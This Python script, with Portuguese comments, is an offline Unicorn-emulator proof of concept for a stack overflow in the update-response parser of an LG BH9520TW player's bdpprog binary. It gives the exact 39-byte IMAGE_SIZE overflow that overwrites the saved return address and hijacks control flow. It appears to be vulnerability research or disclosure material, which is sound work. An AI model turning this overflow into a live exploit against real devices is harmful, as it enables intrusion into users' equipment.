#!/usr/bin/env python3
"""
Prova de conceito (offline) do stack overflow em netupt_op_parse_response_be_data
do bdpprog do LG BH9520TW, usando Unicorn.

Nao executa nada no aparelho. O objetivo e mostrar que um IMAGE_SIZE de 39 bytes
sobrescreve o LR salvo e desvia o PC para o endereco escolhido (aqui 0x00414141,
que fica no .text mapeado e e interceptado antes de executar).
"""
import struct, os
from unicorn import *
from unicorn.arm_const import *

BIN = os.environ.get("BDPP", "./extraido-A/usr/local/bin/bdpprog")
d = open(BIN, "rb").read()

SEG1_OFF, SEG1_VA, SEG1_SZ = 0x0, 0x8000, 0x131BA84
SEG2_OFF, SEG2_VA, SEG2_FSZ, SEG2_MSZ = 0x131C000, 0x132C000, 0x142618, 0x3ADB08

STACK = 0xBE000000
STACK_SZ = 0x00200000
SP0 = 0xBE1FF000

FAKE = 0x70000000
FAKE_SZ = 0x10000
DOC = 0x70000800

TAGS = {
    0x1149E00: b"1",       # UPDATE_CNT
    0x1149E0C: b"01",      # IMAGE_REV
    0x1149E18: b"0",       # REQ_ID
    0x1149C84: b"900",     # RESULT_CD
    0x1149E20: b"x",       # MSG
    0x1149E24: b"http://127.0.0.1:1/x",  # IMAGE_URL
    0x1149E30: b"A" * 36 + bytes([0x41, 0x41, 0x41]),  # IMAGE_SIZE -> LR = 0x00414141
    0x1149E3C: b"x",       # IMAGE_DIR
    0x1149E48: b"x",       # IMAGE_NAME
    0x1149E54: b"x",       # IMAGE_VER
    0x1149E60: b"x",       # CDN_URL
}

mu = Uc(UC_ARCH_ARM, UC_MODE_THUMB)

mu.mem_map(SEG1_VA, (SEG1_SZ + 0xFFF) & ~0xFFF)
mu.mem_write(SEG1_VA, d[SEG1_OFF:SEG1_OFF + SEG1_SZ])

mu.mem_map(SEG2_VA, (SEG2_MSZ + 0xFFF) & ~0xFFF)
mu.mem_write(SEG2_VA, d[SEG2_OFF:SEG2_OFF + SEG2_FSZ])

mu.mem_map(STACK, STACK_SZ)
mu.mem_map(FAKE, FAKE_SZ)

# doc global usado pela funcao
mu.mem_write(0x157436C, struct.pack("<I", DOC))

# strings falsas devolvidas pelo getter de XML
addr = FAKE + 0x1000
tag_ptrs = {}
for tag, val in TAGS.items():
    mu.mem_write(addr, val + b"\x00")
    tag_ptrs[tag] = addr
    addr += 0x100

target_hit = {"pc": None, "saved": None}

def set_thumb(uc, lr):
    # todo o caminho do parser e Thumb; BL usa LR par, mas o CPSR.T continua 1
    cpsr = uc.reg_read(UC_ARM_REG_CPSR) | 0x20
    uc.reg_write(UC_ARM_REG_CPSR, cpsr)
    uc.reg_write(UC_ARM_REG_PC, (lr & ~1) | 1)

def ret0(uc, val=0):
    lr = uc.reg_read(UC_ARM_REG_LR)
    uc.reg_write(UC_ARM_REG_R0, val)
    set_thumb(uc, lr)

def hook_code(uc, address, size, user):
    if address == 0x5DE554:  # xml getter
        tag = uc.reg_read(UC_ARM_REG_R1)
        uc.reg_write(UC_ARM_REG_R0, tag_ptrs.get(tag, 0))
        set_thumb(uc, uc.reg_read(UC_ARM_REG_LR))
        return
    if address == 0x4ADD84:  # strlen
        p = uc.reg_read(UC_ARM_REG_R0)
        n = 0
        while n < 0x2000:
            b = uc.mem_read(p + n, 1)[0]
            if b == 0:
                break
            n += 1
        ret0(uc, n)
        return
    if address == 0x4ADD54:  # strncpy(dst, src, n)
        dst = uc.reg_read(UC_ARM_REG_R0)
        src = uc.reg_read(UC_ARM_REG_R1)
        n = uc.reg_read(UC_ARM_REG_R2)
        if n:
            uc.mem_write(dst, bytes(uc.mem_read(src, n)))
        ret0(uc, dst)
        return
    if address in (0x86B540, 0x754C2C, 0x7545F4, 0x86B4E8, 0x5DE4CC, 0x78DB0C):
        ret0(uc, 0)
        return
    if address == 0x86C792:  # epilogo: pop {r4,r7,pc}
        sp = uc.reg_read(UC_ARM_REG_SP)
        r4, r7, pc = struct.unpack("<III", bytes(uc.mem_read(sp, 12)))
        target_hit["saved"] = pc
        print(f"[epilogo] SP={sp:#x} saved r4={r4:#x} saved r7={r7:#x} saved LR/PC={pc:#x}")
        return
    if address in (0x00414140, 0x00414141, 0x00414142):  # alvo controlado
        target_hit["pc"] = address
        print(f"[ALVO] PC chegou em {address:#x} -- controle de fluxo confirmado")
        uc.emu_stop()
        return

mu.hook_add(UC_HOOK_CODE, hook_code)

cpsr = 0x20  # Thumb
mu.reg_write(UC_ARM_REG_CPSR, cpsr)
mu.reg_write(UC_ARM_REG_SP, SP0)
mu.reg_write(UC_ARM_REG_LR, 0x0086AEF1)  # retorno real do caller (byte alto 0x00)
mu.reg_write(UC_ARM_REG_PC, 0x86C439)

print("iniciando em netupt_op_parse_response_be_data (0x86c438)")
try:
    mu.emu_start(0x86C439, 0, count=200000)
except UcError as e:
    print("UcError:", e)
    print("PC =", hex(mu.reg_read(UC_ARM_REG_PC)), "SP =", hex(mu.reg_read(UC_ARM_REG_SP)))

print("resultado:", target_hit)
